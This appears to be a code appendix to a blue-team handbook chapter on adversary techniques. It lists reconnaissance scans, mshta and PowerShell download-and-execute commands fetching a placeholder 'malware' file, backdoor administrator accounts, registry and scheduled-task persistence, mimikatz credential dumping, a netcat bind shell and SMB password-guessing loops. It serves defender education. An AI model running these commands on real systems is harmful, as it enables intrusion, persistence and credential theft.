# Chapter Four 
Chapter Four focuses on adversary techniques. Any code fragment or short script that is past a single command is preserved here.

## Run DNS Analysis 
These run on recent Kali installs

    #!/bin/sh
    DOM=”www.blueteamhandbook.com”
    WL="/usr/share/wordlists/dnsmap.txt"
    /usr/bin/dnsrecon -d $DOM
    /usr/bin/dnsrecon -d $DOM -D  $WL -t std

## NMAP scans

```
#!/bin/bash
# Build the output filename
DIR="./ir"
OUTFILE="$DIR/scan-aggressive-udp.$(date +%h%d-%H%M%S)"
TARGET="192.168.1.1"
# Run the scan using that filename
nmap -sU -A -oA "$OUTFILE" $TARGET
```

```
OUTFILE="$DIR/scan-aggressive-udp.$(date +%h%d-%H%M%S)"
TARGET="192.168.1.1"
nmap -sSU -p0- --version-all -oA $OUTFILE $TARGET
```

## NSE Scripts

```
#!/bin/bash
DIR="./ir"
OUTFILE="$DIR/scan-aggressive-udp.$(date +%h%d-%H%M%S)"
TARGET="192.168.1.91"
nmap --script=http-methods --script-args \
http-methods.url='/admin',http-methods.unsafe=true $TARGET
```
## LOLBINS

```
mshta.exe c:\path_to\suspect_file.hta
C:\Windows\System32\mshta.exe   
   vbscript:Execute("CreateObject(""WScript.Shell"").Run( 
   ""powershell -ExecutionPolicy Bypass &    
   'C:\Users\victim\Documents\someprogram.ps1'"", 0:close")
"C:\Windows\SysWOW64\mshta.exe" "C:\Users\ACCT\Downloads\
     Invoice.hta"
```
```
powershell.exe -NoP -NonI -Exec Bypass -Command `
  "(New-Object System.Net.WebClient).DownloadFile( `
  'http://example.com/malware.ps1', ' malware.ps1')" 
certutil.exe -urlcache -split -f "http://example.com/malware.exe" "malware.exe"
```
```
$MAL = 'http://example.com/malware.ps1'
powershell.exe -NoP -NonI -Exec Bypass -Command `
"IEX (New-Object System.Net.WebClient).DownloadString($MAL);"
certutil.exe -urlcache -split -f $MAL "malware.exe"
```
## User Accounts

```
net /add user WDAGUtilltyAccount UjZ43mqaz55 /y
net localgroup administrators WDAGUtilltyAccount /add
New-LocalUser -Name "NotGoodGuy" -Password (ConvertTo-SecureString "Passw0rd!123" -AsPlainText -Force)
Add-LocalGroupMember -Group "Administrators" -Member "NotGoodGuy"
schtasks /create /tn "Backdoor" /tr "net /add user attacker Passw0rd! /add" /sc onstart /ru SYSTEM 
```

## ASEPs and Registry Based Persistence

```
reg add "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /v UpdateService /t REG_SZ /d "C:\TMP\Updater.exe -s \\192.168.4.19 'net user' > C:\TMP\updater.log" /f
```

## Scheduled Tasks

```
at 13:00 "C:\TMP\mimikatz.exe sekurlsa::LogonPasswords > C:\TMP\logonpw.txt"
schtasks /create /tn "HackerTask" /tr "C:\Windows\System32\thisissafe.exe" /sc minute /mo 5 /Fschtasks /create /sc minute /mo 5 /f /tn MSFTSystemCheck /tr "C:\TMP\mimikatz.exe sekurlsa::LogonPasswords > C:\TMP\logonpw.txt"
```
## Netcat Backdoor Techniques

```
#!/bin/bash
while [ 1 ]; do
  echo "Starting listener"
  /bin/nc -l -p 8080 -e /bin/bash
done
```

## Password Guessing

```
set IP=192.168.1.50
set SHARE=share
set USER=myuser
for /f %i in (password.lst) do (
    echo %i
    net use \\%IP%\%SHARE% %i /user:%USER% 2>nul && pause
)

for /f %%i in (user.txt) do (
    for /f %%j in (pass.txt) do (
        echo %%i:%%j
        net use \\IP %%j /u:%%i 2>nul
        if not errorlevel 1 (
            echo %%i:%%j >> success.txt
            net use \\IP /del
        )
    )
)

```

